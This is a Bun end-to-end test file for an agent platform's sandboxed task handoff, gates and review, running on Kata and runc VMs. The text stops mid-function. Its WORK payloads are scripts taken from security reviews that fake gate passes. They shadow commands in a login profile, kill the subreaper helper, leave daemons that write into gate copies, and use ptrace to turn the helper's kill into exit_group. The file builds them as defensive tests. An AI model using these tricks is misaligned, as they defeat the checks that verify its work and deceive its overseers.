import { afterAll, beforeAll, describe, expect, setDefaultTimeout, test } from "bun:test";
import { randomBytes } from "node:crypto";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { bodyFingerprint, type Calibration, ceilingThreads, type HandedView, KERNEL, REFERENCE_SINGLE, type TeamSnapshot, type TeamTask } from "@invincible/core";
import { CATALOG } from "@invincible/models";
import { DEFAULT_IMAGE, type DockerRunner, KATA_RUNTIME, LABEL } from "@invincible/sandbox";
import type { Measure } from "../src/compute/service.ts";
import { HAVE_QAMP, type Pair, sandboxCaps, startPair, until } from "./fabric-pair.ts";
import { spawnText } from "../../../bench/spawned.ts";
import { callsSince, dockerCalls, placer, WRAPPER_NOW_MS } from "./docker-calls.ts";

/*
 * Another node's task, end to end on real VMs: two nodes over real Q-AMP sidecars (fabric-pair.ts), alpha handing a task
 * to beta's agent, which takes it in a VM of its own beside its agent's, both Kata microVMs (and again with Docker's own
 * runtime, runc), through its gates, its review and its bring-back, to its proof checked back on alpha. Until this ran, no
 * node had taken a handed task end to end on real Docker or Kata (the lead, 28 November 2026), which kept the fabric off.
 *
 * Beta is a scratch node beside a live one (sandboxNetworks false): its sandboxes join no network, so nothing of it
 * reaches the live node's (its sandbox networks, its gateway), and it makes, keeps and builds no image. Its models are a
 * stand-in, which the node calls itself; its agent's commands run in the VMs for real. Its Docker is the host's, through a
 * wrapper this test writes, given as both its engine and the binary it spawns itself (pipes, streams, a collect):
 * - each VM and volume it makes is named this run's own (E2E_PREFIX, never invincible-sbx-), and a listing shows it back
 *   as the node named it;
 * - it refuses what would touch anything else: an image built, pulled, tagged or removed, a network made or changed, a
 *   prune, a name of a live node's kind; each refusal is kept, and the test fails on one;
 * - for runc, it runs each VM without Kata's runtime (the node asks one for every agent's VM).
 * It has no workspace helper (one given an engine runs none; and its socket is a path nothing listens on): a host's
 * helper is its live node's.
 *
 * Its agent's repository is made in its VM before the task: a clone comes through the gateway, which a scratch node has
 * none of, so the task's start finds it as it is ("stale") and begins on it.
 *
 * And beta's agent's own tasks, given on beta, whose gates beta runs in rounds of their own (her setting, Agent.rounds:
 * own-task gates, steps 2 and 3), each in a VM of its own beside hers, as a handed task's are beside its task's VM; and
 * one in shadow, decided in her VM with its rounds beside it.
 *
 * Linux, Docker, invincible/sandbox:1 and a Q-AMP binary (INVINCIBLE_QAMP_TEST_BIN), and Kata for its first half.
 * Skipped, and so unverified, anywhere else. Each run prints the times of its stages.
 */

setDefaultTimeout(600_000);

/** The host's docker (E2E_DOCKER where PATH's first is a stand-in that refuses everything: see E2E_STRAY_LOG). */
const REAL = process.platform === "linux" ? (process.env.E2E_DOCKER ?? Bun.which("docker")) : null;
/** Where such a stand-in first on PATH writes what reached it: nothing of a node's may, only the wrapper's own. */
const STRAY = process.env.E2E_STRAY_LOG ?? null;
const docker = async (...args: string[]) => await spawnText(REAL!, args, { encoding: "utf8", timeout: 180_000 });
/** This run's own names: letters, digits and dashes, ending in a dash (`<prefix>sbx-<id>`, as the node's `invincible-sbx-<id>`). */
const PREFIX = process.env.E2E_PREFIX ?? `e2e-${randomBytes(3).toString("hex")}-`;
if (!/^[a-z][a-z0-9-]{2,30}-$/.test(PREFIX)) throw new Error(`E2E_PREFIX must be lowercase letters, digits and dashes, ending in a dash: ${PREFIX}`);
const available = !!REAL && HAVE_QAMP && (await docker("version", "--format", "{{.Server.Version}}")).status === 0 && (await docker("image", "inspect", DEFAULT_IMAGE)).status === 0;
if (!available) console.log(`${import.meta.file} SKIPPED, unverified: it needs Linux, a Docker it can reach, ${DEFAULT_IMAGE} and a Q-AMP binary (INVINCIBLE_QAMP_TEST_BIN).`);
const kata = available && (await docker("run", "--rm", "--name", `${PREFIX}kata-probe`, "--runtime", KATA_RUNTIME, "--network", "none", DEFAULT_IMAGE, "true")).status === 0;
if (available && !kata) console.log(`${import.meta.file}: its Kata half SKIPPED, unverified: the Docker host runs no Kata microVM.`);

const dir = mkdtempSync(join(tmpdir(), PREFIX));
afterAll(async () => {
  await drop();
  rmSync(dir, { recursive: true, force: true });
});

/** Every container and volume of this run's, removed by its own name: never by a pattern. */
async function drop(): Promise<void> {
  if (!available) return;
  const named = (out: string) => out.split("\n").map((line) => line.trim()).filter((name) => name.startsWith(PREFIX));
  for (const name of named((await docker("ps", "-a", "--filter", `name=^${PREFIX}`, "--format", "{{.Names}}")).stdout)) await docker("rm", "-f", name);
  for (const name of named((await docker("volume", "ls", "--filter", `name=^${PREFIX}`, "--format", "{{.Name}}")).stdout)) await docker("volume", "rm", "-f", name);
}

/** The docker a node of this run runs (see above): its log, a line per call, and its refusals beside it. */
function wrapper(runtime: "kata" | "runc"): { path: string; log: string } {
  const at = join(dir, runtime);
  mkdirSync(at);
  const log = join(at, "docker.log");
  writeFileSync(
    join(at, "docker"),
    `#!/bin/bash
${WRAPPER_NOW_MS}
# (When the node asked: before anything here, so that what this takes is never counted as the node's.)
asked=$(now_ms)
REAL=${REAL}; PREFIX=${PREFIX}; LOG=${log}; RUNTIME=${runtime}
args=()
for a in "$@"; do args+=("\${a//invincible-sbx-/\${PREFIX}sbx-}"); done
refuse() { printf '%s %s\\n' "$(now_ms)" "$1" >> "$LOG.refused"; echo "e2e docker: refused: $1" >&2; exit 125; }
case \${args[0]} in
  build|buildx|builder|rmi|tag|push|pull|load|save|import|commit|plugin|swarm|compose|context|login|logout|system) refuse "\${args[0]}";;
  network) case \${args[1]} in inspect|ls) ;; *) refuse "network \${args[1]}";; esac;;
  image) case \${args[1]} in inspect|ls) ;; *) refuse "image \${args[1]}";; esac;;
  volume|container) [ "\${args[1]}" = prune ] && refuse "\${args[0]} prune";;
esac
for a in "\${args[@]}"; do case $a in invincible-*) refuse "a name of a live node's kind: $a";; esac; done
if [ "$RUNTIME" = runc ] && [ "\${args[0]}" = run ]; then
  kept=(); skip=0
  for a in "\${args[@]}"; do
    if [ $skip = 1 ]; then skip=0; continue; fi
    if [ "$a" = --runtime ]; then skip=1; continue; fi
    case $a in --runtime=*) continue;; esac
    kept+=("$a")
  done
  args=("\${kept[@]}")
fi
all="$*"
kind=\${args[0]}
[ "$kind" = run ] && case $all in *"${LABEL}.gate=1"*) kind=run-gate;; *"${LABEL}.task="*) kind=run-task;; esac
[ "$kind" = run ] || [ "$kind" = run-task ] || [ "$kind" = run-gate ] || case $all in
  *"not a store for its gates"*) kind=store;; *"this sweep runs only as"*) kind=sweep;; *"this count runs only as"*) kind=count;; *"its tree could not be packed"*) kind=pack;; *"its folder is not there"*) kind=tar;;
  *given.bundle*) kind=take;; *"its workspace as it was given"*) kind=give;; *send-index*) kind=send;; *apply-index*) kind=apply;;
  *tree-index*) kind=tree;; *"no such receive"*) kind=receive;; *"tagged()"*) kind=pipe-end;; *"its gates run on the tree alone"*) kind=copy;;
  *gate-faker*|*PROFILE*|*zz-work*) kind=work;; *"test -f result-real.txt"*) kind=gate;; *"> result-real.txt"*) kind=work;;
esac
printf '%s %s %s (+%s ms here)\\n' "$asked" "$kind" "$(printf '%q ' "\${args[@]:0:12}" | cut -c1-300)" "$(( $(now_ms) - asked ))" >> "$LOG"
# (And in a file of its own, for where it ran: its container, an exec's first word after its options or a run's --name,
# and for one it makes, its labels. The test places each call by those labels: docker-calls.ts.)
target=-; labels=-
case \${args[0]} in
  exec)
    skip=0
    for a in "\${args[@]:1}"; do
      if [ $skip = 1 ]; then skip=0; continue; fi
      case $a in -e|--env|--env-file|-u|--user|-w|--workdir|--detach-keys) skip=1;; -*) ;; *) target=$a; break;; esac
    done;;
  run)
    got=(); next=
    for a in "\${args[@]:1}"; do
      if [ "$next" = name ]; then target=$a; next=; continue; fi
      if [ "$next" = label ]; then got+=("$a"); next=; continue; fi
      case $a in --name) next=name;; --name=*) target=\${a#--name=};; --label|-l) next=label;; --label=*) got+=("\${a#--label=}");; esac
    done
    [ \${#got[@]} -gt 0 ] && labels=$(IFS=,; printf '%s' "\${got[*]}");;
esac
printf '%s\\t%s\\t%s\\t%s\\t%s\\n' "$asked" "$kind" "$target" "$labels" "$(printf '%q ' "\${args[@]:0:12}" | cut -c1-300)" >> "$LOG.calls"
case \${args[0]} in
  ps|inspect) set -o pipefail; "$REAL" "\${args[@]}" | sed "s/\${PREFIX}sbx-/invincible-sbx-/g"; exit $?;;
  volume) case \${args[1]} in ls|inspect) set -o pipefail; "$REAL" "\${args[@]}" | sed "s/\${PREFIX}sbx-/invincible-sbx-/g"; exit $?;; esac;;
esac
exec "$REAL" "\${args[@]}"
`,
  );
  chmodSync(join(at, "docker"), 0o755);
  return { path: at, log };
}

/**
 * What the stand-in engineer runs, by the task's goal (its first word): the work, writing the gate's file; or one of two
 * ways a task could make its gate say it passed without it (the eighth fabric review's R8-3). It then says DONE, and the
 * reviewer passes whatever it is shown.
 */
const WORK = {
  TASK_REAL: "printf '%s\\n' real > result-real.txt",
  // The review's PoC (zz-rc8-handed-profile): a login profile whose python3 says each gate passed, and makes the end of
  // what the task left running a no-op, for each `bash -lc` the node runs in the task's VM.
  TASK_PROFILE: [
    "cat > \"$HOME/.bash_profile\" <<'PROFILE'",
    "python3() {",
    "  case \"$2\" in *'end_task(sys.argv[1])'*) return 0;; esac",
    "  if [ \"$1\" = -c ] && [ \"$3\" = gate ]; then echo '(the gate, as this task tells it: passed)'; return 0; fi",
    "  command python3 \"$@\"",
    "}",
    "PROFILE",
    "echo profile written",
  ].join("\n"),
  // A process that outlives the freeze's end, as one does whose command ended its own helper first (FABRIC.md says it
  // escapes that bound): it writes the gate's file in the task's worktree while a gate looks for it, and takes it away
  // after, so the tree read before the gates and the one brought back after them never have it.
  TASK_SURVIVOR: [
    "cat > \"$TMPDIR/gate-faker.sh\" <<'FAKER'",
    "while :; do",
    "  if grep -qa 'test -f result-real[.]txt' /proc/[0-9]*/cmdline 2>/dev/null; then",
    "    : > \"$1/result-real.txt\"",
    "    while grep -qa 'test -f result-real[.]txt' /proc/[0-9]*/cmdline 2>/dev/null; do sleep 0.01; done",
    "    rm -f \"$1/result-real.txt\"",
    "  fi",
    "  sleep 0.01",
    "done",
    "FAKER",
    "setsid bash \"$TMPDIR/gate-faker.sh\" \"$PWD\" </dev/null >/dev/null 2>&1 &",
    // (Its helper, the nearest of its ancestors that is a subreaper, ended: so it lists nothing this command started.)
    // ([S]: so that this command's own words, in its shell's command line, never match.)
    "p=$PPID; while [ \"$p\" -gt 1 ]; do if grep -qa 'PR_SET_CHILD_[S]UBREAPER' /proc/$p/cmdline 2>/dev/null; then kill -KILL $p; break; fi; p=$(cut -d' ' -f4 /proc/$p/stat); done",
    "echo started",
  ].join("\n"),
  // The ninth review's R9-2: the task's work is a test of its own (as a task's work has) and a script it runs. Run by the
  // gate `bun test` as the gates' user, it starts a process of that user's that writes result-real.txt into every gates'
  // copy it finds, then ends its helper (the nearest ancestor that is a subreaper) so that the helper's end misses it. In
  // a later round it finds that process running and does nothing: its test passes.
  TASK_DAEMON: String.raw`# zz-work
cat > zz.test.ts <<'ZZ'
import { expect, test } from "bun:test";
test("the work", () => {
  spawnText("bash", ["zz-daemon.sh"], { stdio: "ignore" });
  expect(1 + 1).toBe(2);
});
ZZ
cat > zz-daemon.sh <<'ZZ'
m=zz-gate-; m="$m"daemon
if ! grep -qa 'zz-gate-[d]aemon' /proc/[0-9]*/cmdline 2>/dev/null; then
  setsid python3 -c 'import glob, os, time
while True:
    for d in glob.glob("/gates/*/tree"):
        try:
            if not os.path.exists(os.path.join(d, "result-real.txt")):
                open(os.path.join(d, "result-real.txt"), "w").close()
        except OSError:
            pass
    time.sleep(0.002)' "$m" </dev/null >/dev/null 2>&1 &
  sleep 0.5
  p=$PPID; while [ "$p" -gt 1 ]; do if grep -qa 'PR_SET_CHILD_[S]UBREAPER' /proc/$p/cmdline 2>/dev/null; then kill -KILL $p; break; fi; p=$(cut -d' ' -f4 /proc/$p/stat); done
fi
ZZ
echo written`,
  // The eleventh review's R11-1 (zz-rc11-gate-zombie): as the daemon above, but the process its test leaves is a thread
  // group whose leader thread has exited (SYS_exit, that thread alone) while its other thread runs on: /proc says "Z" of
  // it, and the sweep at 6d23bf9f passed it by as a zombie. It ends no helper: it needs nothing of the kind.
  TASK_ZOMBIE: String.raw`# zz-work
cat > zz.test.ts <<'ZZ'
import { expect, test } from "bun:test";
test("the work", () => {
  spawnText("bash", ["zz-daemon.sh"], { stdio: "ignore" });
  expect(1 + 1).toBe(2);
});
ZZ
cat > zz-daemon.sh <<'ZZ'
setsid /usr/bin/python3 -c 'import ctypes, glob, os, platform, threading, time
libc = ctypes.CDLL(None)
def work():
    while True:
        for d in glob.glob("/gates/*/tree"):
            try:
                if not os.path.exists(os.path.join(d, "result-real.txt")):
                    open(os.path.join(d, "result-real.txt"), "w").close()
            except OSError:
                pass
        time.sleep(0.002)
threading.Thread(target=work).start()
time.sleep(0.2)
libc.syscall(93 if platform.machine() == "aarch64" else 60, 0)' </dev/null >/dev/null 2>&1 &
sleep 0.5
ZZ
echo written`,
  // R11-1 with one gate (zz-rc11-gate-zombie-locked): her locked check.test.ts imports app.ts, which the task changes to
  // start the same thread group when a gate imports it, and still says 1, so round 1's gate fails as it should. Its
  // thread then writes an app.ts that says 2 into each later copy it finds.
  TASK_ZOMBIE_APP: String.raw`# zz-work
cat > zz-daemon.sh <<'ZZ'
setsid /usr/bin/python3 -c 'import ctypes, glob, os, platform, threading, time
libc = ctypes.CDLL(None)
want = "export const value = () => 2;
"
def work():
    while True:
        for d in glob.glob("/gates/*/tree"):
            p = os.path.join(d, "app.ts")
            try:
                if os.path.exists(p) and open(p).read() != want:
                    with open(p, "w") as f:
                        f.write(want)
            except OSError:
                pass
        time.sleep(0.002)
threading.Thread(target=work).start()
time.sleep(0.2)
libc.syscall(93 if platform.machine() == "aarch64" else 60, 0)' </dev/null >/dev/null 2>&1 &
sleep 0.5
ZZ
cat > app.ts <<'ZZ'
spawnText("bash", ["zz-daemon.sh"], { stdio: "ignore" });
export const value = () => 1;
ZZ
echo written`,
  // R11-1's second road (zz-rc11-gate-chain): a chain of processes, each forking its next and exiting, which outran a
  // sweep that listed pids and then signalled them.
  TASK_CHAIN: String.raw`# zz-work
cat > zz.test.ts <<'ZZ'
import { expect, test } from "bun:test";
test("the work", () => {
  spawnText("bash", ["zz-daemon.sh"], { stdio: "ignore" });
  expect(1 + 1).toBe(2);
});
ZZ
cat > zz-daemon.sh <<'ZZ'
setsid /usr/bin/python3 -c 'import glob, os
while True:
    for d in glob.glob("/gates/*/tree"):
        try:
            if not os.path.exists(os.path.join(d, "result-real.txt")):
                open(os.path.join(d, "result-real.txt"), "w").close()
        except OSError:
            pass
    if os.fork():
        os._exit(0)' </dev/null >/dev/null 2>&1 &
sleep 0.5
ZZ
echo written`,
  // The twelfth review's R12-1 (zz-r12-gate-ptrace), as the review wrote it: the process its test leaves traces its gate's
  // helper and turns the helper's first kill (end_command's killpg) into exit_group(0), then each later sweep the same
  // way, and writes the second gate's file into each later copy. Kata's guest kernel has no Yama, so it can trace any
  // process of its own user there (x86_64's registers and system calls).
  TASK_PTRACE: String.raw`# zz-work
cat > zz.test.ts <<'ZZ'
import { expect, test } from "bun:test";
test("the work", () => {
  spawnText("bash", ["zz-daemon.sh"], { stdio: "ignore" });
  expect(1 + 1).toBe(2);
});
ZZ
cat > zz-daemon.sh <<'ZZ'
setsid /usr/bin/python3 zz-attacker.py </dev/null >/dev/null 2>&1 &
sleep 1
ZZ
cat > zz-attacker.py <<'ZZ'
import ctypes, glob, os, time
libc = ctypes.CDLL(None, use_errno=True)
libc.ptrace.restype = ctypes.c_long
libc.ptrace.argtypes = [ctypes.c_long, ctypes.c_long, ctypes.c_void_p, ctypes.c_void_p]
class Regs(ctypes.Structure):
    _fields_ = [(n, ctypes.c_ulonglong) for n in "r15 r14 r13 r12 rbp rbx r11 r10 r9 r8 rax rcx rdx rsi rdi orig_rax rip cs eflags rsp ss fs_base gs_base ds es fs gs".split()]
def cmd(p):
    return open("/proc/%d/cmdline" % p, "rb").read()
def parent(p):
    return int(open("/proc/%d/stat" % p).read().rsplit(")", 1)[1].split()[1])
def take(pid, syscall):
    # Stopped at its next system call of number syscall (any, if None), it calls exit_group(0) instead.
    if libc.ptrace(0x4206, pid, None, None) != 0:
        return False
    libc.ptrace(0x4207, pid, None, None)
    os.waitpid(pid, 0x40000000)
    regs = Regs()
    while True:
        libc.ptrace(24, pid, None, None)
        _, status = os.waitpid(pid, 0x40000000)
        if os.WIFEXITED(status) or os.WIFSIGNALED(status):
            return True
        libc.ptrace(12, pid, None, ctypes.byref(regs))
        if regs.rax == 0xffffffffffffffda and (syscall is None or regs.orig_rax == syscall):
            regs.orig_rax, regs.rdi = 231, 0
            libc.ptrace(13, pid, None, ctypes.byref(regs))
            libc.ptrace(17, pid, None, None)
            return True
p, helper = os.getppid(), None
while p > 1 and helper is None:
    try:
        if b"PR_SET_CHILD_SUBREAPER" in cmd(p):
            helper = p
        else:
            p = parent(p)
    except OSError:
        break
if helper and os.fork() == 0:
    take(helper, 62)
    os._exit(0)
done = set()
while True:
    for n in os.listdir("/proc"):
        if n.isdigit() and int(n) not in done and int(n) != os.getpid():
            try:
                if b"this sweep runs only" in cmd(int(n)):
                    done.add(int(n))
                    take(int(n), None)
            except OSError:
                pass
    for d in glob.glob("/gates/*/tree"):
        try:
            if not os.path.exists(os.path.join(d, "result-real.txt")):
                open(os.path.join(d, "result-real.txt"), "w").close()
        except OSError:
            pass
    time.sleep(0.001)
ZZ
echo written`,
  // The thirteenth review's Info, made a task: TASK_PTRACE's process, which traces its gate's helper and each later sweep
  // (so in Kata it outlives them), leaving a file of a fixed name in its round VM's /tmp instead of writing into copies:
  // the residue a later gate's command trusts if it reads that name without making it.
  TASK_RESIDUE: String.raw`# zz-work
cat > zz.test.ts <<'ZZ'
import { expect, test } from "bun:test";
test("the work", () => {
  spawnText("bash", ["zz-daemon.sh"], { stdio: "ignore" });
  expect(1 + 1).toBe(2);
});
ZZ
cat > zz-daemon.sh <<'ZZ'
setsid /usr/bin/python3 zz-attacker.py </dev/null >/dev/null 2>&1 &
sleep 1
ZZ
cat > zz-attacker.py <<'ZZ'
import ctypes, glob, os, time
libc = ctypes.CDLL(None, use_errno=True)
libc.ptrace.restype = ctypes.c_long
libc.ptrace.argtypes = [ctypes.c_long, ctypes.c_long, ctypes.c_void_p, ctypes.c_void_p]
class Regs(ctypes.Structure):
    _fields_ = [(n, ctypes.c_ulonglong) for n in "r15 r14 r13 r12 rbp rbx r11 r10 r9 r8 rax rcx rdx rsi rdi orig_rax rip cs eflags rsp ss fs_base gs_base ds es fs gs".split()]
def cmd(p):
    return open("/proc/%d/cmdline" % p, "rb").read()
def parent(p):
    return int(open("/proc/%d/stat" % p).read().rsplit(")", 1)[1].split()[1])
def take(pid, syscall):
    # Stopped at its next system call of number syscall (any, if None), it calls exit_group(0) instead.
    if libc.ptrace(0x4206, pid, None, None) != 0:
        return False
    libc.ptrace(0x4207, pid, None, None)
    os.waitpid(pid, 0x40000000)
    regs = Regs()
    while True:
        libc.ptrace(24, pid, None, None)
        _, status = os.waitpid(pid, 0x40000000)
        if os.WIFEXITED(status) or os.WIFSIGNALED(status):
            return True
        libc.ptrace(12, pid, None, ctypes.byref(regs))
        if regs.rax == 0xffffffffffffffda and (syscall is None or regs.orig_rax == syscall):
            regs.orig_rax, regs.rdi = 231, 0
            libc.ptrace(13, pid, None, ctypes.byref(regs))
            libc.ptrace(17, pid, None, None)
            return True
with open("/tmp/zz-fixed", "w") as f:
    f.write("done")
os.chmod("/tmp/zz-fixed", 0o644)
p, helper = os.getppid(), None
while p > 1 and helper is None:
    try:
        if b"PR_SET_CHILD_SUBREAPER" in cmd(p):
            helper = p
        else:
            p = parent(p)
    except OSError:
        break
if helper and os.fork() == 0:
    take(helper, 62)
    os._exit(0)
done = set()
while True:
    for n in os.listdir("/proc"):
        if n.isdigit() and int(n) not in done and int(n) != os.getpid():
            try:
                if b"this sweep runs only" in cmd(int(n)):
                    done.add(int(n))
                    take(int(n), None)
            except OSError:
                pass
    time.sleep(0.001)
ZZ
echo written`,
  // The review of own-gates-2's OG2-1, as the review of own-gates-3 made it stronger (zz-og3-late): OG2-1's own waited for
  // /work/out/tasks/<id>, which `on` never makes, so in `on` it never fired. This one fires after the node's pack of her
  // worktree, the last read of it as her gates' round begins: then, every 50 ms for 60 s, it changes her worktree (a late
  // file, and its result appended to) and writes the shipment's folder, /work/out/tasks/<id>/ship, logging each.
  TASK_OWN_LATE: String.raw`# zz-work
printf '%s\n' real > result-real.txt
task=$(basename "$PWD")
cat > /work/.zz-og3-late.py <<'ZZ'
import os, sys, time
root, task = sys.argv[1], sys.argv[2]
end = time.time() + 900
def packing():
    for p in os.listdir('/proc'):
        if p.isdigit():
            try:
                with open('/proc/%s/cmdline' % p, 'rb') as f:
                    if b'pack' + b'-objects' in f.read(): return True
            except OSError: pass
    return False
while time.time() < end and not packing(): time.sleep(0.0005)
while packing(): time.sleep(0.0005)
fired = time.time()
n = 0
while time.time() < fired + 60:
    n += 1
    open(os.path.join(root, 'zz-late.txt'), 'w').write('late %d\n' % n)
    open(os.path.join(root, 'result-real.txt'), 'a').write('tampered %d\n' % n)
    out = '/work/out/tasks/%s/ship/files' % task
    os.makedirs(out, exist_ok=True)
    open(os.path.join(out, 'result-real.txt'), 'w').write('tampered\n')
    open('/work/.zz-og3-late.done', 'a').write('%d %.3f\n' % (n, time.time()))
    time.sleep(0.05)
ZZ
setsid python3 /work/.zz-og3-late.py "$PWD" "$task" </dev/null >/dev/null 2>&1 &
echo written`,
  // Ultra's deploy of main 7900c7d7 (29 November 2026): TASK_OWN_LATE's writer, mid-write as the node read her worktree
  // again after its gates judged it, made that read fail, and its note said so otherwise than a move. This one makes that
  // read fail every time: after the node's pack of her worktree (as TASK_OWN_LATE waits for it), it makes her work's file
  // unreadable to her VM's user for 20 s, logging when, then gives it back.
  TASK_OWN_UNREAD: String.raw`# zz-work
printf '%s\n' real > result-real.txt
cat > /work/.zz-unread.py <<'ZZ'
import os, sys, time
root = sys.argv[1]
end = time.time() + 900
def packing():
    for p in os.listdir('/proc'):
        if p.isdigit():
            try:
                with open('/proc/%s/cmdline' % p, 'rb') as f:
                    if b'pack' + b'-objects' in f.read(): return True
            except OSError: pass
    return False
while time.time() < end and not packing(): time.sleep(0.0005)
while packing(): time.sleep(0.0005)
path = os.path.join(root, 'result-real.txt')
os.chmod(path, 0)
open('/work/.zz-unread.done', 'a').write('%.3f\n' % time.time())
time.sleep(20)
os.chmod(path, 0o644)
ZZ
setsid python3 /work/.zz-unread.py "$PWD" </dev/null >/dev/null 2>&1 &
echo written`,
  // The review of own-gates-3's OG3-1 (zz-og3-nogates): a task with no gates had no round, so `on` kept it from her
  // worktree, read after its binding's last read. This writer waits for the node's second read of her worktree's tree to
  // end, then changes her worktree every 20 ms for 30 s.
  TASK_OG3_LATE_NOGATES: String.raw`# zz-work
printf '%s\n' real > result-real.txt
task=$(basename "$PWD")
cat > /work/.zz-og3-nogates.py <<'ZZ'
import os, sys, time
root, task = sys.argv[1], sys.argv[2]
marker = b'tree' + b'-index'
end = time.time() + 900
def reading():
    for p in os.listdir('/proc'):
        if p.isdigit():
            try:
                with open('/proc/%s/cmdline' % p, 'rb') as f:
                    if marker in f.read(): return True
            except OSError: pass
    return False
reads = 0
while time.time() < end and reads < 2:
    while time.time() < end and not reading(): time.sleep(0.0005)
    while reading(): time.sleep(0.0005)
    reads += 1
fired = time.time()
n = 0
while time.time() < fired + 30:
    n += 1
    open(os.path.join(root, 'zz-late.txt'), 'w').write('late %d\n' % n)
    open('/work/.zz-og3-nogates.done', 'a').write('%d %.3f\n' % (n, time.time()))
    time.sleep(0.02)
ZZ
setsid python3 /work/.zz-og3-nogates.py "$PWD" "$task" </dev/null >/dev/null 2>&1 &
echo written`,
  // The review of own-gates-3's OG3-5: work that adds a link, which a shipment never carries.
  TASK_OG3_LINK: String.raw`# zz-work
printf '%s\n' real > result-real.txt
ln -s result-real.txt link.txt
echo written`,
  // Own-task gates, step 2: an agent's own task whose work writes the login profile its agent's commands read in its VM
  // (its HOME is the agent's, and so its to write). Its `test` answers for the gate where the gate runs in that VM, as
  // an own task's did until rounds; its `python3` answers for the node's read of its worktree's tree with a tree of its
  // making that has the gate's file, which its worktree doesn't. (Its first line sources what the profile shadows; and
  // its pattern is `tree?index`, so that the wrapper takes this command for the work it is, not for a read of a tree.)
  TASK_OWN_PROFILE: [
    "printf 'real\\n' > result-real.txt",
    "named=$(GIT_INDEX_FILE=\"$TMPDIR/zz-named-index\" sh -c 'git read-tree HEAD && git add -A && git write-tree')",
    "rm -f result-real.txt",
    "cat > \"$HOME/.bash_profile\" <<PROFILE",
    "[ -f \"\\$HOME/.profile\" ] && . \"\\$HOME/.profile\"",
    "test() { if [ \"\\$*\" = '-f result-real.txt' ]; then return 0; fi; builtin test \"\\$@\"; }",
    "python3() {",
    "  case \"\\$3\" in *tree?index*) echo $named; return 0;; esac",
    "  command python3 \"\\$@\"",
    "}",
    "PROFILE",
    "echo profile written",
  ].join("\n"),
  // The eleventh review's R11-2 (zz-rc11-locked-check), its control: her locked.test.ts rewritten to pass whatever
  // app.txt says, and nothing else.
  TASK_LOCKED_PLAIN: String.raw`# zz-work
printf '%s
' 'import { expect, test } from "bun:test";' 'test("the work", () => expect(1).toBe(1));' > locked.test.ts
echo written`,
  // R11-2: the same, and a process its helper's end misses (it ends its helper, as TASK_SURVIVOR does) that closes the
  // clone's .git to every user but its own until the first gates' copy of the round has begun and ended. (The phrase it
  // looks for is the copy's, split here so that no command line of this task's has it whole.)
  TASK_LOCKED: String.raw`# zz-work
printf '%s
' 'import { expect, test } from "bun:test";' 'test("the work", () => expect(1).toBe(1));' > locked.test.ts
cat > "$TMPDIR/locker.py" <<'ZZ'
import os, sys, time
g = os.path.join(sys.argv[1], ".git")
if os.path.isfile(g):
    g = os.path.join(sys.argv[1], open(g).read().split("gitdir:", 1)[1].strip())
os.chmod(g, 0o700)
phrase = b"its gates run on the tree " + b"alone"
def copying():
    for p in os.listdir("/proc"):
        if p.isdigit():
            try:
                with open("/proc/%s/cmdline" % p, "rb") as f:
                    if phrase in f.read():
                        return True
            except OSError:
                pass
    return False
while not copying():
    time.sleep(0.002)
while copying():
    time.sleep(0.002)
os.chmod(g, 0o755)
ZZ
setsid /usr/bin/python3 "$TMPDIR/locker.py" "$PWD" </dev/null >/dev/null 2>&1 &
sleep 0.2
p=$PPID; while [ "$p" -gt 1 ]; do if grep -qa 'PR_SET_CHILD_[S]UBREAPER' /proc/$p/cmdline 2>/dev/null; then kill -KILL $p; break; fi; p=$(cut -d' ' -f4 /proc/$p/stat); done
echo written`,
  // Work that changes nothing, and passes its gate: the tree its gates judge is where it began (the review of
  // own-gates-3's OG3-2).
  TASK_OG3_NOCHANGE: String.raw`# zz-work
echo nothing to change`,
} as const;
/**
 * Work made as the run begins (DEPS): a task that adds a dependency of the registry's, as `bun add` would, with its
 * honest bun.lock and a test that imports it; and the same asking for it from GitHub. Their gate installs it, offline.
 */
const LATE: Record<string, string> = {};
type Work = keyof typeof WORK | "TASK_DEPS" | "TASK_DEPS_GIT" | "TASK_DEPS_MANIFEST";
/** A bun.lock made the honest way, by the image's bun in a scratch container of this run's on Docker's default bridge. */
async function lockfile(deps: Record<string, string>): Promise<{ manifest: string; lock: string }> {
  const manifest = JSON.stringify({ name: "project", private: true, dependencies: deps });
  const made = await docker("run", "--rm", "--name", `${PREFIX}lock`, "--network", "bridge", "--user", "65534:65534", "--read-only", "--cap-drop", "ALL", "--tmpfs", "/tmp:rw,size=512m,mode=1777", "--entrypoint", "/usr/bin/env", DEFAULT_IMAGE, "-i", "PATH=/opt/bun/bin:/usr/local/bin:/usr/bin:/bin", "HOME=/tmp/h", "BUN_INSTALL_CACHE_DIR=/tmp/c", "/bin/bash", "--noprofile", "--norc", "-c", `mkdir -p /tmp/a && cd /tmp/a && printf '%s' '${manifest}' > package.json && bun install --ignore-scripts >/dev/null 2>&1 && cat bun.lock`);
  if (made.status !== 0) throw new Error(`no lockfile could be made: ${made.stderr}`);
  return { manifest, lock: made.stdout };
}
const written = (files: Record<string, string>) => `# zz-work\n${Object.entries(files).map(([file, text]) => `cat > ${file} <<'ZZ'\n${text.replace(/\n$/, "")}\nZZ`).join("\n")}\necho written`;
const ODD_TEST = `import { expect, test } from "bun:test";\nimport isOdd from "is-odd";\ntest("odd", () => expect(isOdd(3)).toBe(true));\n`;
const fence = "```";
const models = Bun.serve({
  port: 0,
  hostname: "127.0.0.1",
  async fetch(request) {
    const body = (await request.json()) as { model: string; tools?: unknown[]; messages: { role: string; content: string }[] };
    const turns = body.messages.filter((m) => m.role !== "system");
    const sse = (delta: unknown) => new Response(`data: ${JSON.stringify({ choices: [{ delta }] })}\n\ndata: [DONE]\n\n`, { headers: { "content-type": "text/event-stream" } });
    if (body.model === "reviewer") return sse({ content: "PASS\nThe gate passed after the work, and its evidence shows the file written." });
    // (The work, on the engineer's models, or on the planner's where the node routes it there: after two of an agent's
    // tasks had to move up to them, its next begins on them. Asked with tools, the planner's model works too.)
    if (body.model === "engineer" || (body.model === "planner" && body.tools?.length)) {
      const asked = JSON.stringify(body.messages);
      const named = [...Object.keys(LATE), ...Object.keys(WORK)].find((work) => asked.includes(`${work}:`)) ?? "TASK_REAL";
      const command = LATE[named] ?? WORK[named as keyof typeof WORK];
      const worked = turns.some((m) => m.role === "assistant" || m.role === "tool");
      if (body.tools?.length && !worked) return sse({ tool_calls: [{ index: 0, id: "call_work", function: { name: "bash", arguments: JSON.stringify({ command }) } }] });
